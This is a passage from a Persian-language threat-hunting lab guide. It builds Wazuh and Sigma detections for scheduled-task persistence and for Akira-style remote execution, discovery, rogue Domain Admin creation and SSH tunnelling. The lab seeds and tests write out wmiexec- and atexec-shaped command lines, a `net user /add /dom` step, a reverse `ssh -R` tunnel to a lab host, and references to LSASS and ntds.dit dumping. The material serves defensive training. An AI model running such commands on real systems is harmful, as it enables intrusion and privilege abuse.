  (10.10.99.5:443). 474 beacons 2027-03-10 09:15 -> 2027-03-15 07:45 (window end), still active.
Created: 2027-03-10 09:12:47 by CORP\it.admin, interactive logon (type 2) 09:08:31, LogonId 0x3e1f2a7.
Evidence: archives queries and exports in /cases/hunt/H-2027-00{1,2,3}/ (sha256 in each folder).
Not done by hunt: no containment, task and file left in place, it.admin not contacted.
Open questions: is it.admin compromised? what else did session 0x3e1f2a7 do (09:08-09:20)? other hosts?
ATT&CK v20.1: T1053.005, T1036.004, T1059.003, T1071.001, T1573
```

- ‏«Not done by hunt» مهم است. IR باید بداند چه چیزی دست‌نخورده است.
- سؤال‌های باز را به‌جای جواب‌های حدسی بنویس.

#### نصب و آزمون rule‌ها

روی wazuh با root :

```bash
cp /root/L3-01/L3-01-wazuh-rules.xml /var/ossec/etc/rules/
chown wazuh:wazuh /var/ossec/etc/rules/L3-01-wazuh-rules.xml && chmod 660 /var/ossec/etc/rules/L3-01-wazuh-rules.xml
/var/ossec/bin/wazuh-analysisd -t && systemctl restart wazuh-manager
```

‏event‌های eventchannel را با API ‏logtest تست کن، مثل L1-02 بخش 3.7.4. سند 4698 بخش 3.3 را از Discover با «Inspect» کپی کن، فقط بخش `data.win` را به شکل event خام برگردان و به API بده.
انتظار :

```text
**Phase 3: Completed filtering (rules).
    id: '103101'
    level: '12'
    description: 'L3-01 (H-2027-001): scheduled task \MicrosoftEdgeUpdateTaskMachineHealth on WS02.corp.internal runs a script/ProgramData action every few minutes (created by it.admin)'
    groups: '['local', 'l301', 'l301_hunt', 'windows', 'persistence']'
    mitre.id: '['T1053.005']'
```

اگر rule نهایی 101725 یا یک rule داخلی بود، shadowing است (L1-02 بخش 2.6). ‏ID آن را به `<if_sid>` ‏rule ما اضافه کن.

آزمون مثبت واقعی : snapshot را برگردان، Plant را دوباره اجرا کن، و در Threat Hunting بازه‌ی 15 دقیقه :

```text
rule.groups:l301_hunt and agent.name:WS02
```

انتظار : 103101 در ساخت task، و بعد از اولین اجرا 103111 و 103110 برای هر اجرا.
‏103110 هر 15 دقیقه یک alert ‏level 8 می‌سازد. در production این را با یک rule فرزند و `frequency` به یک alert در ساعت جمع کن، یا level را پایین‌تر بگذار و روی 103111 تکیه کن. تصمیم در hunt record.

#### hunt record ‏H-2027-001، خلاصه

```text
ID: H-2027-001   Type: hypothesis-driven (PEAK)   Hunter: <you>   Date: 2027-03-15   Time box: 1 day (used 6 h)
Hypothesis: attacker persistence via scheduled task on workstations -> task with prevalence 1 in the peer
  group, registered after 2026-12-05, action is a script or outside Program Files/System32.
ATT&CK v20.1: T1053.005, T1036.004
Data: live inventory (API+file+registry) WS01, WS02, DC01 at 2027-03-15 09:30-09:52; Security 4698 and
  TaskScheduler 200/201 in wazuh-archives 2027-03-08 08:00 -> 2027-03-15 08:00. Gap: archives only from
  2027-03-08; tasks deleted before 03-08 are invisible. Known outage 2027-03-12 03:00-03:12.
Method: L3-01-Get-TaskInventory.ps1 ; L3-01-hunt-stack.py tasks --peer-group workstations=WS01,WS02
  --since 2026-12-05 --max-prevalence 1 (normalization rules: --show-rules output attached)
Results: 6 tail rows. 1 malicious (WS02, handed to IR as INC-2027-009). 1 benign admin task (CHG-2027-022,
  hygiene note: created with a personal admin account). 4 benign (state difference / Windows update tasks).
  0 source mismatches, 0 missing SD.
Confidence: high for WS01 and WS02 (complete inventory, elevated). Not applicable to DC01 (single-host group).
Act: rules 103100-103102 (Wazuh), Sigma equivalents; tested with logtest and a re-plant. Ticket ENG-2027-031:
  extend 101725 review to ProgramData and script actions.
Next hunts: tasks created remotely (4698 with RpcCallClientLocality != 0?) ; services with script ImagePath.
```

### 3.7 پاک‌سازی

بعد از این‌که IR (یا خودت در نقش IR) کار را بست :

```powershell
# WS02، CORP\it.admin، elevated
.\L3-01-Invoke-HuntSeed.ps1 -Action Remove
# WS01
.\L3-01-Invoke-HuntSeed.ps1 -Action Remove
# DC01، t0.admin
.\L3-01-Invoke-HuntSeed.ps1 -Action Remove
```

- ‏Remove فقط چیزهایی را پاک می‌کند که خودش ساخته : task، پوشه‌ی `Health`، پوشه‌ی `L301Seed`، و zone.
- ‏sink روی Kali را با Ctrl+C ببند.
- ‏archives : تا پایان L3-01 روشن بماند، چون سناریوی بخش 4 هم به آن نیاز دارد. ISM آن را بعد از 21 روز پاک می‌کند. اگر نمی‌خواهی، `logall_json` را به `no` و `archives: enabled` را به `false` برگردان.
- یا ساده‌تر : همه‌ی VM‌ها را با هم به snapshot ‏`pre_L301_20270310` برگردان (قاعده‌ی L1-03 بخش 2.9). در این حالت index‌های archives روی wazuh هم برمی‌گردند، پس قبلش خروجی‌های hunt را از SRV-LNX01 و ANL01 بیرون ببر.

## 4. سناریوی عملی : شکار رفتارهای یک گزارش نفوذ تازه، بدون IOC

### 4.1 صورت مسئله

پنجشنبه 2027-03-18، 08:30.
مالک lab، در نقش مدیر IT مشتری، یک لینک می‌فرستد :

> گزارش The DFIR Report با عنوان «From Bing Search to Ransomware: Bumblebee and AdaptixC2 Deliver Akira»، منتشرشده در 29 ژوئن 2026. تیم دیگری IOC‌های آخر گزارش را در SIEM گشت و چیزی پیدا نکرد. من مطمئن نیستم این یعنی ما سالمیم. تا دوشنبه بگو آیا رفتارهای این گروه در شبکه‌ی ما هست، و اگر نیست، از کجا مطمئنی.

چرا sweep ‏IOC جواب این سؤال نیست :

- گزارش درباره‌ی نفوذی در جولای 2025 است. زیرساخت مهاجم از آن موقع عوض شده.
- طبق گزارش، Bumblebee نام‌های DGA می‌سازد. فهرست دامنه‌ها فقط همان چند نام دیده‌شده است.
- ‏binary‌ها برای هر قربانی دوباره ساخته می‌شوند. hash پایین Pyramid of Pain است (L1-06).
- ابزارهای اصلی مشروع‌اند : `nltest`، `net`، `wbadmin`، `rundll32`، RustDesk، FileZilla، OpenSSH. هیچ IOC ای برای آن‌ها معنی ندارد.

### 4.2 خواسته‌ها

1. هیچ IOC ای از گزارش استفاده نشود : نه hash، نه IP، نه دامنه، نه نام فایل یا حساب مشخص گزارش.
2. رفتارها از گزارش استخراج و به ATT&CK v20.1 ‏map شوند، با منبع هر ادعا.
3. برای هر رفتار، داده‌ی لازم و وضعیتش در lab معلوم باشد.
4. حداقل چهار فرضیه در دو روز کاری hunt شوند، هر کدام با hunt record.
5. حداقل سه detection تازه با آزمون مثبت.
6. یک خلاصه‌ی مدیریتی کوتاه با سطح اطمینان.

‏ground truth : برای این‌که hunt چیزی برای پیدا کردن داشته باشد، یک همکار (یا خودت با `-Blind` غیرفعال، با آگاهی از این‌که جواب را می‌دانی) زیرمجموعه‌ای امن از این رفتارها را با `L3-01-Invoke-ScenarioSeed.ps1` در lab اجرا می‌کند.
آنچه عمداً شبیه‌سازی **نمی‌شود** : dump کردن LSASS، کپی ntds.dit، بدافزار، و تونل SSH واقعی به Kali. دلیل : در این فصل لازم نیست، و نسخه‌ی کنترل‌شده‌ی دو مورد اول با Atomic Red Team در L3-03 می‌آید. این hunt‌ها با داده‌ی موجود و به شکل «hunt منفی با آزمون پوشش» انجام می‌شوند.

### 4.3 حل

#### گام 1 : از گزارش تا رفتار

گزارش را با سه سؤال بخوان : مهاجم چه کرد، چه ابزاری، و چه ردی گذاشت.
گزارش را خودم با کمک یک ابزار خواندن صفحه خواندم؛ نیمه‌ی دوم صفحه فقط به شکل خلاصه به من رسید. ردیف‌هایی که از آن بخش‌اند با «خ» علامت خورده‌اند و باید روی صفحه‌ی اصلی تأیید شوند (بخش 10.4).

| رفتار در گزارش | فاز | ‏ATT&CK v20.1 | داده‌ی لازم | در lab | اولویت |
|---|---|---|---|---|---|
| ‏MSI تروجان‌شده‌ی یک ابزار شبکه از نتیجه‌ی جست‌وجو، اجرا توسط admin | ‏initial access | ‏T1204.002 | ‏Sysmon 1 فرزندان msiexec، Zeek | جزئی؛ lab اینترنت ندارد | پایین |
| ‏binary سیستمی امضاشده (`consent.exe`) در مسیر AppData با DLL کنار آن (`msimg32.dll`) | ‏execution، stealth | ‏T1574.001 | ‏Sysmon 1 (مسیر و OriginalFileName)، Sysmon 7 | ‏Sysmon 1 بله، Sysmon 7 محدود | بالا : H-2027-004 |
| ‏WmiPrvSE که یک binary تغییرنام‌داده یا `cmd.exe /Q /c powershell -e` می‌سازد | ‏execution | ‏T1047، T1059.001، T1036.003 | ‏Sysmon 1 | بله | بالا : H-2027-005 |
| ‏discovery : `systeminfo`، `nltest /dclist:`، `whoami /groups`، `nltest /domain_trusts`، `net group "domain admins" /dom`، `quser /server:` | ‏discovery | ‏T1082، T1482، T1033، T1069.002 | ‏Sysmon 1 یا 4688 | بله | متوسط تا بالا : H-2027-006 |
| اجرای راه دور برای dump ‏LSASS با چهار روش در 50 ثانیه : service روی SMB، WMI، scheduled task راه دور، DCOM ‏MMC20 (به lsassy و Impacket نسبت داده شده) | ‏lateral movement، credential access | ‏T1569.002، T1047، T1053.005، T1021.003، T1003.001 | ‏7045 و 4697، Sysmon 1، 4698 و 4699، 4624 نوع 3 | بله | بالا : H-2027-005 |
| ‏`rundll32.exe ...\comsvcs.dll` با ordinal و PID برای dump ‏LSASS | ‏credential access | ‏T1003.001 | ‏Sysmon 1، Sysmon 10 روی lsass | ‏Sysmon 1 بله؛ Sysmon 10 فقط با fragment ‏L2-06 | بالا، بدون شبیه‌سازی |
| ‏`wbadmin start backup` با `-include:` روی ntds.dit و hive‌ها | ‏credential access | ‏T1003.003 | ‏Sysmon 1 روی DC01 | بله | بالا، بدون شبیه‌سازی |
| ‏حساب دامنه‌ی تازه با نام شبیه حساب backup، و افزودن به Enterprise Admins | ‏persistence | ‏T1136.002، T1098.007 | ‏4720، 4728، 4756 روی DC01، Sysmon 1 | بله | بالا : H-2027-007 |
| ‏RustDesk به‌عنوان service روی چند سرور | ‏C2، persistence | ‏T1219، T1543.003 | ‏7045، Sysmon 1 | بله | متوسط : H-2027-008 |
| تونل SSH معکوس از Windows برای رساندن RDP (خ) | ‏C2 | ‏T1572 | ‏Sysmon 1 برای `ssh.exe`، Zeek ‏conn طولانی روی 22 | بله | متوسط : H-2027-008 |
| ‏FileZilla با SFTP، بیش از 75 GB | ‏exfiltration | ‏T1048 | ‏Zeek conn، بایت خروجی | بله | این دور نه؛ checklist ‏L2-05 |
| حذف shadow copy با WMI | ‏impact | ‏T1490 | ‏Sysmon 1 | بله | ‏hunt نه؛ وقتی این را دیدی، دیر است. فقط detection |
| ‏beacon ‏AdaptixC2 روی HTTP | ‏C2 | ‏T1071.001 | ‏Zeek | بله | روش H-2027-003 دوباره اجرا می‌شود |

دو نکته درباره‌ی این جدول :

- ‏ID‌ها را خودم با v20.1 map کرده‌ام. گزارش فهرست ID دارد، ولی نسخه‌ی ATT&CK آن را نمی‌دانم. جای چند تکنیک بعد از تقسیم Defense Evasion در v19 عوض شده؛ tactic ‏T1574.001 و T1036.003 را با سایت ATT&CK چک کن.
- ستون «در lab» مهم‌ترین ستون است. hunt روی داده‌ای که نداری، فقط یک gap است.

#### گام 2 : آماده بودن داده

| داده | وضعیت | اثر |
|---|---|---|
| ‏Sysmon 1 روی DC01، WS01، WS02 | کامل در archives از 2027-03-08 | ‏H-004 تا H-008 |
| ‏Sysmon 7 ‏(ImageLoad) | ‏sysmon-modular فقط مجموعه‌ی محدودی از image load‌ها را log می‌کند. load شدن `msimg32.dll` از AppData را تضمین نمی‌کند | ‏gap برای نیمه‌ی DLL ‏H-004. ‏ENG ticket |
| ‏Sysmon 10 روی lsass | فقط اگر `L2-06-sysmon-lsass-fragment.xml` را ادغام کرده‌ای | اگر نه، gap |
| ‏Security 4624، 4698، 4699، 4720، 4728، 4756 | بله، audit ‏BASE-01 و BASE-03 | ‏H-005 و H-007 |
| ‏System 7045 | بله | ‏H-005 و H-008 |
| ‏5145 روی DC01 | بستگی به audit «Detailed File Share» دارد که در BASE-03 تنظیم شده یا نه؛ مطمئن نیستم | ‏SYSVOL access گزارش را نمی‌شود hunt کرد مگر چک کنی |
| ‏Zeek conn | بله | ‏H-008 و beacon |

پنجره‌ی داده : 2027-03-15 08:00 تا 2027-03-22 08:00.

#### گام 3 : فرضیه‌ها

| ‏ID | فرضیه (خلاصه‌ی ABLE) | روش |
|---|---|---|
| ‏H-2027-004 | ‏binary ای با `OriginalFileName` یک فایل System32 از مسیری بیرون از `C:\Windows` اجرا شده | ‏stacking ‏(OriginalFileName، پوشه‌ی normalize شده) |
| ‏H-2027-005 | ‏`cmd.exe` یا `powershell.exe` با parent ‏WmiPrvSE، services، svchost ‏Schedule یا mmc ‏-Embedding، با شکل خروجی‌گرفتن Impacket؛ یا task ای که کمتر از دو دقیقه بعد از ساخت پاک شده | ‏stacking جفت parent و child، جفت 4698 و 4699 |
| ‏H-2027-006 | یک کاربر در 10 دقیقه حداقل 4 ابزار discovery متفاوت اجرا کرده | ‏date_histogram و cardinality |
| ‏H-2027-007 | حساب دامنه‌ی تازه‌ای با نام شبیه حساب سرویس که در inventory حساب‌های سرویس نیست، یا عضویت تازه در گروه‌های Tier 0 | ‏4720، 4728، 4756 و فهرست L2-06 |
| ‏H-2027-008 | ‏`ssh.exe` روی Windows با `-R` یا `-L`، service تازه‌ی RMM، یا اتصال TCP خروجی طولانی روی 22 | ‏stacking ‏7045، Sysmon 1، Zeek |

#### گام 4 : داده‌ی سناریو

همکار، پنجشنبه 2027-03-18 بعدازظهر و جمعه صبح، این‌ها را اجرا کرد (بعد از hunt ‏Reveal می‌شود) :

```powershell
# WS02، CORP\it.admin، elevated : باز کردن موقت firewall برای WMI و Remote Scheduled Tasks
.\L3-01-Invoke-ScenarioSeed.ps1 -Part Target
# WS01، CORP\it.admin، elevated : discovery، WMI راه دور، scheduled task راه دور به WS02
.\L3-01-Invoke-ScenarioSeed.ps1 -Part Operator -Target WS02
# DC01، CORP\t0.admin : حساب تازه با نام شبیه backup و افزودن به Domain Admins
.\L3-01-Invoke-ScenarioSeed.ps1 -Part Domain
# WS01، روز بعد : عیب‌یابی عادی it.admin برای ticket ‏T-2081 (decoy)
.\L3-01-Invoke-ScenarioSeed.ps1 -Part Decoy
```

- ‏Domain Admins به‌جای Enterprise Admins : در lab تک‌دامنه هر دو Tier 0 هستند. 4728 برای گروه global، 4756 برای گروه universal.
- ‏seed از `Invoke-CimMethod` روی یک CimSession با پروتکل DCOM استفاده می‌کند، شبیه `wmic /node`. WinRM لازم نیست، ولی گروه firewall «Windows Management Instrumentation (WMI)» روی WS02 باید باز باشد. Part ‏Target همین را برای مدت تمرین باز می‌کند و Remove می‌بندد.
- ‏scheduled task راه دور با `schtasks.exe /s` ساخته می‌شود، با نام تصادفی 8 حرفی و خروجی به `C:\Windows\Temp\<name>.tmp`. شکل این command line از رفتار عمومی‌شده‌ی atexec گرفته شده؛ خود Impacket در lab نیست.
- تونل SSH، RMM و dump ‏credential شبیه‌سازی نمی‌شوند (بخش 4.2).

#### گام 5 : اجرا و نتیجه

دوشنبه 2027-03-22. همه‌ی query‌ها روی `wazuh-archives-*` با پنجره‌ی 2027-03-15 08:00 تا 2027-03-22 08:00.

##### H-2027-004 : binary سیستمی در مسیر غیرعادی

```bash
python3 /cases/tools/L3-01-hunt-stack.py relocated \
  --index 'wazuh-archives-4.x-*' --from 2027-03-15T08:00:00Z --to 2027-03-22T08:00:00Z --insecure
```

- ‏`relocated` : اول از خود داده می‌سازد کدام `originalFileName`‌ها از `C:\Windows\System32` یا `SysWOW64` اجرا شده‌اند. بعد هر اجرای همان OriginalFileName از پوشه‌ی دیگری را با prevalence برمی‌گرداند.
- این baseline را از محیط خودت می‌سازد، نه از یک فهرست ثابت. اگر مهاجم از اول در همه‌ی host‌ها بوده، این روش کور است (مسمومیت baseline، بخش 2.9).

خروجی نمونه :

```text
system OriginalFileNames learned from data: 1,204
prev host  originalFileName  image_dir_norm                                                  events
3    *     tiworker.exe      c:\windows\winsxs\<arch>_microsoft-windows-servicingstack_<ver>  14
2    WS*   mpcmdrun.exe      c:\programdata\microsoft\windows defender\platform\<ver>          88
1    DC01  powershell.exe    c:\windows\winsxs\<arch>_microsoft-windows-powershell-exe_<ver>   2
```

- ‏`TiWorker.exe` از WinSxS : servicing ویندوز. عادی.
- ‏`MpCmdRun.exe` از پوشه‌ی platform ‏Defender در ProgramData : Defender خودش را آن‌جا به‌روز می‌کند. این یک مثال عالی است که «ProgramData» به‌تنهایی مشکوک نیست. امضا را چک کن : Microsoft.
- ‏PowerShell از WinSxS روی DC01، دو بار : component store. با زمان یک cumulative update روی DC01 می‌خواند.
- هیچ `consent.exe`، `rundll32.exe` یا binary سیستمی دیگری از AppData، Temp یا ProgramData اجرا نشده.

‏verdict : نتیجه‌ی منفی.
اطمینان : متوسط. نیمه‌ی EXE فرضیه با داده‌ی کامل رد شد. نیمه‌ی DLL ‏(T1574.001) با Sysmon 7 فعلی قابل آزمون نیست. gap ثبت شد.
‏detection : rule ‏103138، برای فهرست کوتاهی از binary‌های auto-elevate و پرسوءاستفاده (`consent.exe`، `fodhelper.exe`، `computerdefaults.exe`، `rundll32.exe`، `regsvr32.exe`، `mshta.exe`) وقتی بیرون از System32 و SysWOW64 اجرا شوند. Sigma عمومی‌تر «System File Execution Location Anomaly» در SigmaHQ هست و گزارش می‌گوید همان روی این حمله fire کرد؛ آن را تبدیل کن به‌جای این‌که از نو بنویسی (L3-02).

##### H-2027-005 : شکل اجرای راه دور

‏Discover :

```text
data.win.system.eventID:1 and data.win.eventdata.parentImage:(*\\WmiPrvSE.exe or *\\services.exe or *\\mmc.exe or *\\svchost.exe) and data.win.eventdata.image:(*\\cmd.exe or *\\powershell.exe) and not data.win.eventdata.parentCommandLine:*Schedule*
```

و جدا، برای task‌ها :

```text
data.win.system.eventID:(4698 or 4699)
```

نتیجه‌ی نمونه، query اول :

| زمان | ‏host | ‏parent | ‏commandLine | ‏user |
|---|---|---|---|---|
| 2027-03-18 13:21:04 | WS02 | ‏`C:\Windows\System32\wbem\WmiPrvSE.exe` | ‏`cmd.exe /Q /c hostname 1> \\127.0.0.1\ADMIN$\__1805376064.47 2>&1` | ‏CORP\it.admin |

- ‏`/Q` : echo خاموش. `/c` : اجرا و خروج.
- ‏`1> \\127.0.0.1\ADMIN$\__<epoch>` : خروجی به share ‏ADMIN$ همان host نوشته می‌شود تا اپراتور از راه دور آن را با SMB بخواند. این شکل در مستندات عمومی detection برای wmiexec ‏Impacket بسیار شناخته‌شده است.
- ‏`1805376064` دقیقاً epoch همان ثانیه است : 2027-03-18 13:21:04 UTC. یعنی نام فایل از زمان ساخته شده.
- ‏user ‏it.admin و نه SYSTEM : WMI process را با حساب فراخوان می‌سازد.
- ‏pivot : 4624 روی WS02 در 13:21:03، `logonType` ‏3، `ipAddress` ‏10.10.10.21، `targetUserName` ‏it.admin. پس اپراتور از WS01 آمده.

نتیجه‌ی نمونه، query دوم، فقط ردیف‌های جفت‌شده :

| زمان | ‏host | ‏event | ‏taskName | ‏subjectUserName |
|---|---|---|---|---|
| 2027-03-18 13:24:30 | WS02 | 4698 | ‏`\kQzTbWmA` | it.admin |
| 2027-03-18 13:24:41 | WS02 | 4699 | ‏`\kQzTbWmA` | it.admin |

‏`TaskContent` آن 4698، فقط بخش action :

```xml
<Exec><Command>cmd.exe</Command><Arguments>/C whoami /all &gt; C:\Windows\Temp\kQzTbWmA.tmp 2&gt;&amp;1</Arguments></Exec>
```

- ساخت تا حذف : 11 ثانیه. task‌های مشروع برای 11 ثانیه ساخته نمی‌شوند.
- نام 8 حرفی تصادفی و فایل خروجی هم‌نام در Temp : همان شکل atexec.
- ‏Sysmon 1 در 13:24:32 : `svchost.exe[Schedule] → cmd.exe /C whoami /all > C:\Windows\Temp\kQzTbWmA.tmp 2>&1` با user ‏SYSTEM.
- 4624 ‏logonType 3 از 10.10.10.21 در 13:24:29.

‏verdict : true positive (seed). دو روش از چهار روش گزارش، از WS01 به WS02.
‏hunt بعدی که از این زاده می‌شود : «WS01 کجاهای دیگر رفت؟» این دیگر hunt نیست؛ scoping حادثه است و به IR می‌رود.
‏detection : 103130 (شکل wmiexec)، 103131 (شکل atexec در 4698)، 103132 (4699 کمتر از 120 ثانیه بعد از 103131 با همان نام task).

##### H-2027-006 : انفجار discovery

‏Dev Tools :

```json
GET wazuh-archives-4.x-*/_search
{
  "size": 0,
  "query": { "bool": { "filter": [
    { "term": { "data.win.system.providerName": "Microsoft-Windows-Sysmon" } },
    { "term": { "data.win.system.eventID": "1" } },
    { "terms": { "data.win.eventdata.originalFileName": ["nltest.exe", "net.exe", "net1.exe", "whoami.exe", "quser.exe", "systeminfo.exe", "nslookup.exe", "dsquery.exe", "adfind.exe"] } },
    { "range": { "timestamp": { "gte": "2027-03-15T08:00:00Z", "lt": "2027-03-22T08:00:00Z" } } } ] } },
  "aggs": { "user": { "terms": { "field": "data.win.eventdata.user", "size": 50 },
    "aggs": { "slot": { "date_histogram": { "field": "timestamp", "fixed_interval": "10m", "min_doc_count": 4 },
      "aggs": { "tools": { "cardinality": { "field": "data.win.eventdata.originalFileName" } },
                "host": { "terms": { "field": "agent.name" } } } } } } }
}
```

- ‏`originalFileName` به‌جای `image` : rename کردن ابزار (مثلاً گزارش یک network scanner تغییرنام‌داده دیده) را خنثی می‌کند. `AdFind.exe` شاید OriginalFileName نداشته باشد؛ مقدارش را در lab چک کن.
- ‏`min_doc_count: 4` : فقط بازه‌های 10 دقیقه‌ای با حداقل چهار اجرا.
- ‏`cardinality` روی ابزار : تنوع، نه تعداد. ده بار `whoami` یک اسکریپت login است؛ پنج ابزار متفاوت در 10 دقیقه شبیه دست انسان یا یک recon script است.
- مرز ثابت 10 دقیقه‌ای می‌تواند یک انفجار را دو تکه کند. اگر نزدیک مرز بود، با `"offset": "5m"` دوباره بگیر.

نتیجه‌ی نمونه :

| ‏user | ‏host | بازه‌ی 10 دقیقه | اجرا | ابزار متفاوت |
|---|---|---|---|---|
| ‏CORP\it.admin | WS01 | 2027-03-18 13:00 | 7 | 6 |
| ‏CORP\it.admin | WS01 | 2027-03-19 09:40 | 5 | 5 |

‏command line‌های بازه‌ی اول، به ترتیب زمان :

```text
13:05:10  systeminfo
13:05:41  nltest /dclist:corp.internal
13:06:02  whoami /groups
13:06:30  nltest /domain_trusts
13:07:15  net group "domain admins" /dom      -> child net1.exe group "domain admins" /dom
13:08:52  quser /server:DC01
```

بازه‌ی دوم :

```text
09:41:03  nltest /dsgetdc:corp.internal
09:41:40  whoami /groups
09:43:12  net user m.ahmadi /dom             -> child net1.exe user m.ahmadi /dom
09:44:05  quser
```

- هر `net.exe` یک `net1.exe` فرزند می‌سازد. در query بالا هر دو شمرده شده‌اند؛ پس بازه‌ی اول در واقع 5 ابزار انسانی متفاوت دارد، نه 6، و بازه‌ی دوم 4، نه 5. در rule ‏103133 ‏net1 را حذف کرده‌ام تا یک دستور دو بار شمرده نشود.
- بازه‌ی اول ترتیب و انتخاب ابزارش تقریباً همان فهرست گزارش است، بدون هیچ دلیل کاری. بعد از آن، در 13:21 اجرای WMI راه دور از همین host شروع شد.
- بازه‌ی دوم با ticket ‏T-2081 می‌خواند : m.ahmadi گزارش داده بود GPO روی او اعمال نمی‌شود. `nltest /dsgetdc` و `net user` روی همان کاربر، کار عیب‌یابی است.

‏verdict : بازه‌ی اول true positive (seed). بازه‌ی دوم benign true positive : رفتار واقعاً رخ داده و شبیه discovery است، ولی مجاز است.
‏detection : 103133 (پایه، level 3) و 103134 ‏(frequency : 4 بار در 600 ثانیه برای یک user). FP از admin‌ها قطعی است. در production، حساب‌های admin شناخته‌شده را با یک CDB list به level پایین‌تر ببر و برای حساب‌های غیر admin ‏level بالا نگه دار.

##### H-2027-007 : حساب Tier 0 تازه

‏Discover، فقط DC01 :

```text
agent.name:DC01 and data.win.system.eventID:(4720 or 4728 or 4732 or 4756)
```

نتیجه‌ی نمونه :

| زمان | ‏event | ‏targetUserName | ‏memberName یا جزئیات | ‏subjectUserName |
|---|---|---|---|---|
| 2027-03-16 07:12:44 | 4720 | n.karimi | – | t0.admin |
| 2027-03-18 13:31:15 | 4720 | svc_veeam.bkp | – | t0.admin |
| 2027-03-18 13:31:40 | 4728 | Domain Admins | ‏CN=svc_veeam.bkp,CN=Users,DC=corp,DC=internal | t0.admin |

- ردیف 16 مارس : کاربر تازه با ticket ‏HR-2027-044، بدون عضویت در گروه Tier 0.
- ردیف‌های 18 مارس : حساب تازه با نام شبیه حساب سرویس backup، 25 ثانیه بعد عضو Domain Admins.
- آیا این از قبل detection داشت؟ بله. rule ‏100304 ‏BASE-03 روی 4728 با RID ‏512 ‏level 14 ‏fire کرد. Threat Hunting : `rule.id:100304` در همان زمان. hunt این‌جا یک detection موجود را تأیید کرد. این هم نتیجه‌ی مفیدی است.
- ‏context تازه‌ای که hunt اضافه کرد : `svc_veeam.bkp` در `etc/lists/l206/l206-service-accounts` ‏(L2-06) نیست. یعنی «حساب سرویسی که هیچ‌کس ثبتش نکرده».
- ‏Sysmon 1 روی DC01 در 13:31:15 : `net.exe user svc_veeam.bkp * /add /dom` با parent ‏`powershell.exe`. ستاره یعنی password به‌صورت تعاملی پرسیده شده و در command line نیست. گزارش password را در command line دیده بود؛ این تفاوت را بنویس، چون rule باید هر دو را بگیرد.

‏verdict : true positive (seed). کشف آن واقعاً کار 100304 بود، نه hunt.
‏detection : 103135 (`net user ... /add` با `/dom` در Sysmon 1)، 103136 (4720 با نام شبیه سرویس یا backup که در فهرست حساب‌های سرویس L2-06 نیست).

##### H-2027-008 : تونل و RMM

سه query :

```text
data.win.system.eventID:1 and data.win.eventdata.originalFileName:"ssh.exe"
data.win.system.channel:"System" and data.win.system.eventID:7045
```

```text
event.dataset:conn AND destination.port:22 AND source.ip:"10.10.10.0/24" | groupby source.ip destination.ip
```

(سومی در Hunt ‏Security Onion.)

نتیجه‌ی نمونه :

- ‏`ssh.exe` روی هیچ host ویندوزی اجرا نشده.
- ‏7045 : دو service در پنجره، هر دو روی WS02 در 2027-03-17 : `Sysmon64` و `SysmonDrv`. علت : upgrade آزمایشی Sysmon به 15.22 روی WS02 با uninstall و install دوباره، در CHG-2027-024. با change ticket می‌خواند. (به‌روزرسانی config با `-c` سرویس تازه نمی‌سازد؛ فقط نصب دوباره می‌سازد.)
- ‏Zeek : فقط 10.10.10.21 و 10.10.10.30 به 10.10.10.30 روی 22. یعنی SSH داخلی admin به SRV-LNX01. هیچ SSH خروجی از LAN.

آیا query‌ها اگر رفتار رخ داده بود آن را می‌دیدند؟
آزمون پوشش، روی WS01 : `ssh.exe -V`. یک Sysmon 1 با OriginalFileName ‏`ssh.exe` باید در چند ثانیه در archives باشد. در نمونه آمد.
‏Zeek هر TCP به 22 را می‌بیند، به شرط این‌که از LAN رد شود.

‏verdict : نتیجه‌ی منفی. اطمینان : بالا برای ssh روی Windows و SSH خروجی از LAN. متوسط برای RMM، چون فقط نصب به شکل service را دیدیم؛ RMM ‏portable بدون service در 7045 نیست. برای آن hunt جدا روی Sysmon 1 و Zeek ‏ssl با نام سرویس‌های RMM لازم است (backlog).
‏detection : 103137 (`ssh.exe` با `-R`، `-L` یا `-D` روی Windows).

#### گام 6 : detection‌ها و آزمون

| ‏rule | از hunt | آزمون مثبت |
|---|---|---|
| ‏103130 | ‏H-005 | ‏Part ‏Operator دوباره |
| ‏103131، 103132 | ‏H-005 | همان |
| ‏103133، 103134 | ‏H-006 | همان، 4 ابزار در کمتر از 10 دقیقه |
| ‏103135، 103136 | ‏H-007 | ‏Part ‏Domain دوباره با نام دیگر (`-AccountName svc_sqlbkp.tmp`) |
| ‏103137 | ‏H-008 | روی WS01 : `ssh.exe -N -R 13389:127.0.0.1:3389 nobody@10.10.99.5 -o ConnectTimeout=3`. اتصال شکست می‌خورد، ولی Sysmon 1 ساخته می‌شود |
| ‏103138 | ‏H-004 | کپی `C:\Windows\System32\consent.exe` به `C:\Users\Public\` و اجرای آن. ویندوز ممکن است اجرای consent را بی‌نتیجه ببندد؛ فقط Sysmon 1 لازم است |

آزمون 103138 و 103137 را بعد از snapshot انجام بده و بعد فایل‌ها را پاک کن.
بعد از نصب rule‌ها، Part ‏Operator را دوباره اجرا کن. Threat Hunting، 30 دقیقه :

```text
rule.groups:l301_hunt and rule.id:[103130 TO 103138]
```

خروجی نمونه :

| زمان | ‏host | ‏rule.id | ‏level | توضیح |
|---|---|---|---|---|
| 2027-03-22 14:05:39 | WS01 | 103134 | 10 | ‏burst of discovery tools by CORP\it.admin on WS01.corp.internal within 10 minutes |
| 2027-03-22 14:06:20 | WS02 | 103130 | 13 | ‏WMI-spawned cmd.exe writes output to ADMIN$ share on WS02.corp.internal ... |
| 2027-03-22 14:06:51 | WS02 | 103131 | 12 | ‏task \hYpLmQwE on WS02.corp.internal runs cmd.exe with output to Windows\Temp ... |
| 2027-03-22 14:07:02 | WS02 | 103132 | 13 | ‏task \hYpLmQwE deleted on WS02.corp.internal less than 2 minutes after creation ... |

‏FP روی گذشته : Wazuh rule‌ها را روی داده‌ی قدیمی دوباره اجرا نمی‌کند.
پس معادل DQL هر rule را روی archives همان 7 روز بزن. اگر جز seed و decoy چیزی برگشت، آن FP‌های آینده‌ی rule است. در نمونه، فقط 103134 روی decoy ‏T-2081 هم برمی‌گشت؛ آن را با level در CDB ‏admin حل کردیم.

#### گام 7 : خلاصه‌ی مدیریتی

```text
موضوع : بررسی رفتارهای گزارش Akira (The DFIR Report، 2026-06-29) در شبکه، 18 تا 22 مارس 2027
پاسخ کوتاه : پنج رفتار اصلی گزارش را بدون استفاده از IOC بررسی کردیم.
  دو رفتار پیدا شد (اجرای راه دور از WS01 به WS02، و ساخت یک حساب Domain Admin تازه). هر دو بخشی از
